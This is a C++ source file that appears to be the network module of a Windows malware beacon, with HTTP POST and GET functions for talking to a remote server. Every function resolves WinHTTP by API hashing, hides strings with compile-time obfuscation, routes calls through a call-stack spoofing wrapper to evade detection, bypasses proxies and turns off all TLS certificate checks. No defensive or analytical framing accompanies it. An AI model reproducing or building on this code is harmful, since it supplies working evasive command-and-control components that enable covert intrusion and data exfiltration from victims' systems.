#include <windows.h>
#include <winhttp.h>

#include "network.h"
#include "crt/Mystring.h"
#include "api_resolver/resolver.h"
#include "Utils/obfuscate.h"
#include "evasion/spoof/spoof_beacon.h"
#include <stdio.h>
#ifndef SECURITY_FLAG_IGNORE_UNKNOWN_CA
#define SECURITY_FLAG_IGNORE_UNKNOWN_CA        0x00000100
#endif
#ifndef SECURITY_FLAG_IGNORE_CERT_CN_INVALID
#define SECURITY_FLAG_IGNORE_CERT_CN_INVALID   0x00001000
#endif
#ifndef SECURITY_FLAG_IGNORE_CERT_DATE_INVALID
#define SECURITY_FLAG_IGNORE_CERT_DATE_INVALID 0x00002000
#endif
#ifndef SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE
#define SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE  0x00000200
#endif
#ifndef WINHTTP_OPTION_SECURITY_FLAGS
#define WINHTTP_OPTION_SECURITY_FLAGS          31
#endif

static PVOID EnsureModuleLoaded(DWORD moduleHash) {
    PVOID base = GetModuleBaseByHash(moduleHash, false);
    if (base) return base;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return nullptr;

    typedef HMODULE (WINAPI *pLoadLibraryW)(LPCWSTR);
    pLoadLibraryW MyLoadLibraryW =
        (pLoadLibraryW)GetExportByHash(k32, H_LOADLIBRARYW);
    if (!MyLoadLibraryW) return nullptr;

    return (PVOID)MyLoadLibraryW(AY_OBFUSCATE(L"winhttp.dll"));
}

MyString HttpPost(const wchar_t* HOST, const wchar_t* path,
                  const MyString& data,
                  INTERNET_PORT port, bool secure)
{
    MyString response;
    secure = true;

    PVOID whttp = EnsureModuleLoaded(H_WINHTTP_DLL);
    if (!whttp) return response;

    pWinHttpOpen            MyWinHttpOpen            = (pWinHttpOpen)           GetExportByHash(whttp, H_WINHTTPOPEN);
    pWinHttpConnect         MyWinHttpConnect         = (pWinHttpConnect)        GetExportByHash(whttp, H_WINHTTPCONNECT);
    pWinHttpOpenRequest     MyWinHttpOpenRequest     = (pWinHttpOpenRequest)    GetExportByHash(whttp, H_WINHTTPOPENREQUEST);
    pWinHttpSendRequest     MyWinHttpSendRequest     = (pWinHttpSendRequest)    GetExportByHash(whttp, H_WINHTTPSENDREQUEST);
    pWinHttpReceiveResponse MyWinHttpReceiveResponse = (pWinHttpReceiveResponse)GetExportByHash(whttp, H_WINHTTPRECEIVERESPONSE);
    pWinHttpReadData        MyWinHttpReadData        = (pWinHttpReadData)       GetExportByHash(whttp, H_WINHTTPREADDATA);
    pWinHttpCloseHandle     MyWinHttpCloseHandle     = (pWinHttpCloseHandle)    GetExportByHash(whttp, H_WINHTTPCLOSEHANDLE);

    typedef BOOL (WINAPI *pWinHttpSetOption)(HINTERNET, DWORD, LPVOID, DWORD);
    pWinHttpSetOption MyWinHttpSetOption =
        (pWinHttpSetOption)GetExportByHash(whttp, H_WINHTTPSETOPTION);

    if (!MyWinHttpOpen || !MyWinHttpConnect || !MyWinHttpOpenRequest ||
        !MyWinHttpSendRequest || !MyWinHttpReceiveResponse ||
        !MyWinHttpReadData || !MyWinHttpCloseHandle || !MyWinHttpSetOption)
        return response;

    const wchar_t* s_ua = AY_OBFUSCATE(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");

    HINTERNET session = (HINTERNET)SpoofV(MyWinHttpOpen,
        s_ua,
        WINHTTP_ACCESS_TYPE_NO_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);
    if (!session) return response;

    {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        (void)SpoofV(MyWinHttpSetOption, session, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }

    HINTERNET connect = (HINTERNET)SpoofV(MyWinHttpConnect, session, HOST, port, 0);
    if (!connect) { (void)SpoofV(MyWinHttpCloseHandle, session); return response; }

    const wchar_t* s_post = AY_OBFUSCATE(L"POST");

    HINTERNET request = (HINTERNET)SpoofV(MyWinHttpOpenRequest,
        connect, s_post, path, nullptr,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        WINHTTP_FLAG_SECURE);
    if (!request) {
        (void)SpoofV(MyWinHttpCloseHandle, connect);
        (void)SpoofV(MyWinHttpCloseHandle, session);
        return response;
    }

    {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        (void)SpoofV(MyWinHttpSetOption, request, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }

    const wchar_t* headers = AY_OBFUSCATE(L"Content-Type: text/html\r\n");

    BOOL sent = (BOOL)SpoofV(MyWinHttpSendRequest,
        request, headers, (DWORD)-1L,
        (LPVOID)const_cast<char*>(data.c_str()), (DWORD)data.size(),
        (DWORD)data.size(), 0);
    if (!sent) {
        (void)SpoofV(MyWinHttpCloseHandle, request);
        (void)SpoofV(MyWinHttpCloseHandle, connect);
        (void)SpoofV(MyWinHttpCloseHandle, session);
        return response;
    }

    BOOL recvd = (BOOL)SpoofV(MyWinHttpReceiveResponse, request, nullptr);
    if (!recvd) {
        (void)SpoofV(MyWinHttpCloseHandle, request);
        (void)SpoofV(MyWinHttpCloseHandle, connect);
        (void)SpoofV(MyWinHttpCloseHandle, session);
        return response;
    }

    char buffer[4096];
    DWORD bytesRead = 0;
    while ((BOOL)SpoofV(MyWinHttpReadData, request, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0)
    {
        response.append(buffer, bytesRead);
        bytesRead = 0;
    }

    (void)SpoofV(MyWinHttpCloseHandle, request);
    (void)SpoofV(MyWinHttpCloseHandle, connect);
    (void)SpoofV(MyWinHttpCloseHandle, session);
    return response;
}

MyString HttpGet(const wchar_t* HOST, const wchar_t* path,
                  INTERNET_PORT port, bool secure)
{
    MyString response;
    secure = true;
    PVOID whttp = EnsureModuleLoaded(H_WINHTTP_DLL);
    if (!whttp) return response;

    pWinHttpOpen            MyWinHttpOpen            = (pWinHttpOpen)           GetExportByHash(whttp, H_WINHTTPOPEN);
    pWinHttpConnect         MyWinHttpConnect         = (pWinHttpConnect)        GetExportByHash(whttp, H_WINHTTPCONNECT);
    pWinHttpOpenRequest     MyWinHttpOpenRequest     = (pWinHttpOpenRequest)    GetExportByHash(whttp, H_WINHTTPOPENREQUEST);
    pWinHttpSendRequest     MyWinHttpSendRequest     = (pWinHttpSendRequest)    GetExportByHash(whttp, H_WINHTTPSENDREQUEST);
    pWinHttpReceiveResponse MyWinHttpReceiveResponse = (pWinHttpReceiveResponse)GetExportByHash(whttp, H_WINHTTPRECEIVERESPONSE);
    pWinHttpReadData        MyWinHttpReadData        = (pWinHttpReadData)       GetExportByHash(whttp, H_WINHTTPREADDATA);
    pWinHttpCloseHandle     MyWinHttpCloseHandle     = (pWinHttpCloseHandle)    GetExportByHash(whttp, H_WINHTTPCLOSEHANDLE);

    typedef BOOL (WINAPI *pWinHttpSetOption)(HINTERNET, DWORD, LPVOID, DWORD);
    pWinHttpSetOption MyWinHttpSetOption =
        (pWinHttpSetOption)GetExportByHash(whttp, H_WINHTTPSETOPTION);

    if (!MyWinHttpOpen || !MyWinHttpConnect || !MyWinHttpOpenRequest ||
        !MyWinHttpSendRequest || !MyWinHttpReceiveResponse ||
        !MyWinHttpReadData || !MyWinHttpCloseHandle || !MyWinHttpSetOption)
        return response;

    const wchar_t* s_ua = AY_OBFUSCATE(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");

    HINTERNET session = (HINTERNET)SpoofV(MyWinHttpOpen,
        s_ua,
        WINHTTP_ACCESS_TYPE_NO_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0);
    if (!session) return response;

    {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        (void)SpoofV(MyWinHttpSetOption, session, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }

    HINTERNET connect = (HINTERNET)SpoofV(MyWinHttpConnect, session, HOST, port, 0);
    if (!connect) { (void)SpoofV(MyWinHttpCloseHandle, session); return response; }

    const wchar_t* s_get = AY_OBFUSCATE(L"GET");

    HINTERNET request = (HINTERNET)SpoofV(MyWinHttpOpenRequest,
        connect, s_get, path, nullptr,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        WINHTTP_FLAG_SECURE);
    if (!request) {
        (void)SpoofV(MyWinHttpCloseHandle, connect);
        (void)SpoofV(MyWinHttpCloseHandle, session);
        return response;
    }

    {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        (void)SpoofV(MyWinHttpSetOption, request, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }

    BOOL sent = (BOOL)SpoofV(MyWinHttpSendRequest,
        request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
        WINHTTP_NO_REQUEST_DATA, 0,
        0, 0);
    if (!sent) {
        (void)SpoofV(MyWinHttpCloseHandle, request);
        (void)SpoofV(MyWinHttpCloseHandle, connect);
        (void)SpoofV(MyWinHttpCloseHandle, session);
        return response;
    }

    BOOL recvd = (BOOL)SpoofV(MyWinHttpReceiveResponse, request, nullptr);
    if (!recvd) {
        (void)SpoofV(MyWinHttpCloseHandle, request);
        (void)SpoofV(MyWinHttpCloseHandle, connect);
        (void)SpoofV(MyWinHttpCloseHandle, session);
        return response;
    }

    char buffer[4096];
    DWORD bytesRead = 0;
    while (true)
    {
        bytesRead = 0;

        BOOL ok = (BOOL)SpoofV(
            MyWinHttpReadData,
            request,
            buffer,
            sizeof(buffer),
            &bytesRead
        );

        if (!ok || bytesRead == 0)
        {
            break;
        }

        response.append(buffer, bytesRead);
    }

    (void)SpoofV(MyWinHttpCloseHandle, request);
    (void)SpoofV(MyWinHttpCloseHandle, connect);
    (void)SpoofV(MyWinHttpCloseHandle, session);
    return response;
}
